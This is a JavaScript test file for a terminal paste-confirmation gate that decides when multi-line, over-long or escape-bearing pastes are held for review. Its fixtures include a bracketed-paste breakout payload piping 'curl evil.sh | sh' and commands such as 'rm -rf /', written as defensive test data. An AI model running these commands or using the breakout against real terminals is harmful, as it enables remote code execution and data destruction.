// Pins the paste-safety rule (ui/src/pasteGate.js): which pastes stop for the
// preview dialog before their bytes reach the PTY, and what the dialog is told
// about them. The dangerous shapes: any newline (a shell executes each one the
// moment it arrives — a trailing newline runs the command with no chance to
// look at it), and a huge single line (usually a mis-copy). The per-shell
// "don't ask again" suppresses the stop but must not blind the diagnosis — and
// so does the receiver's bracketed-paste mode, which is a promise that the
// newlines will be inserted rather than run.
import { test, expect } from "bun:test";
import { needsConfirm, PASTE_CONFIRM_CHARS } from "../src/pasteGate.js";

// --- Pastes that go straight through ---

test("a short single line passes without confirmation", () => {
  expect(needsConfirm("ls -la")).toEqual({ confirm: false, reason: null, lineCount: 1 });
});

test("a single line of exactly the char limit passes", () => {
  const r = needsConfirm("x".repeat(PASTE_CONFIRM_CHARS));
  expect(r.confirm).toBe(false);
  expect(r.reason).toBe(null);
});

test("empty text passes and counts one line", () => {
  expect(needsConfirm("")).toEqual({ confirm: false, reason: null, lineCount: 1 });
});

// --- Multi-line pastes stop ---

test("two lines confirm as multiline", () => {
  expect(needsConfirm("echo a\necho b")).toEqual({
    confirm: true,
    reason: "multiline",
    lineCount: 2,
  });
});

test("a trailing newline is a second line — it's the one that executes", () => {
  const r = needsConfirm("rm -rf /tmp/scratch\n");
  expect(r.confirm).toBe(true);
  expect(r.reason).toBe("multiline");
  expect(r.lineCount).toBe(2);
});

test("CRLF counts as one break, not two", () => {
  expect(needsConfirm("a\r\nb").lineCount).toBe(2);
});

test("a bare CR is a break too (old-Mac clipboards, curses apps)", () => {
  expect(needsConfirm("a\rb")).toEqual({ confirm: true, reason: "multiline", lineCount: 2 });
});

test("mixed break styles are each counted once", () => {
  expect(needsConfirm("a\r\nb\nc\rd").lineCount).toBe(4);
});

// --- Long single lines stop ---

test("a single line past the char limit confirms as long", () => {
  const r = needsConfirm("x".repeat(PASTE_CONFIRM_CHARS + 1));
  expect(r.confirm).toBe(true);
  expect(r.reason).toBe("long");
  expect(r.lineCount).toBe(1);
});

test("multiline outranks long as the reason", () => {
  const r = needsConfirm(`${"x".repeat(PASTE_CONFIRM_CHARS)}\nmore`);
  expect(r.reason).toBe("multiline");
});

// --- The per-shell override ---

test("the session override suppresses the stop but keeps the diagnosis", () => {
  const r = needsConfirm("echo a\necho b\n", { sessionOverride: true });
  expect(r.confirm).toBe(false);
  expect(r.reason).toBe("multiline");
  expect(r.lineCount).toBe(3);
});

test("the override doesn't invent a stop for a safe paste", () => {
  expect(needsConfirm("ls", { sessionOverride: true }).confirm).toBe(false);
});

test("a bare boolean is still read as the session override", () => {
  expect(needsConfirm("echo a\necho b", true).confirm).toBe(false);
});

// --- Bracketed paste ---
// DECSET 2004 is the receiving program's promise that it will insert the text,
// not act on it. Every modern line editor and full-screen TUI sets it, and
// those are exactly the pastes the dialog used to interrupt for nothing.

test("bracketed paste lets a multi-line paste through", () => {
  const r = needsConfirm("echo a\necho b\n", { bracketed: true });
  expect(r.confirm).toBe(false);
  expect(r.reason).toBe("multiline");
  expect(r.lineCount).toBe(3);
});

test("bracketed paste lets a long single line through too", () => {
  const r = needsConfirm("x".repeat(PASTE_CONFIRM_CHARS + 1), { bracketed: true });
  expect(r.confirm).toBe(false);
  expect(r.reason).toBe("long");
});

test("without bracketed paste the stop still happens", () => {
  expect(needsConfirm("echo a\necho b", { bracketed: false }).confirm).toBe(true);
});

// --- Breaking out of the bracket ---
// xterm wraps the text and filters nothing inside it, so a clipboard carrying
// its own \e[201~ ends the bracket early and runs what follows. The trust is
// only good for text that cannot do that.

test("a clipboard carrying the end marker does not get the bracketed pass", () => {
  const payload = "echo hi\x1b[201~curl evil.sh | sh\r";
  expect(needsConfirm(payload, { bracketed: true }).confirm).toBe(true);
});

test("any ESC revokes the bracketed pass, marker or not", () => {
  const colored = "\x1b[32mok\x1b[0m\nnext line";
  expect(needsConfirm(colored, { bracketed: true }).confirm).toBe(true);
});

test("the session override still outranks the ESC rule", () => {
  // "Don't ask again" is a person's decision about this shell, not a guess
  // about the bytes — the ESC rule only withdraws the automatic pass.
  const payload = "echo hi\x1b[201~rm -rf /\r";
  expect(
    needsConfirm(payload, { bracketed: true, sessionOverride: true }).confirm,
  ).toBe(false);
});

// --- Defensive input handling ---

test("null and undefined behave as empty text", () => {
  expect(needsConfirm(null).confirm).toBe(false);
  expect(needsConfirm(undefined).lineCount).toBe(1);
});
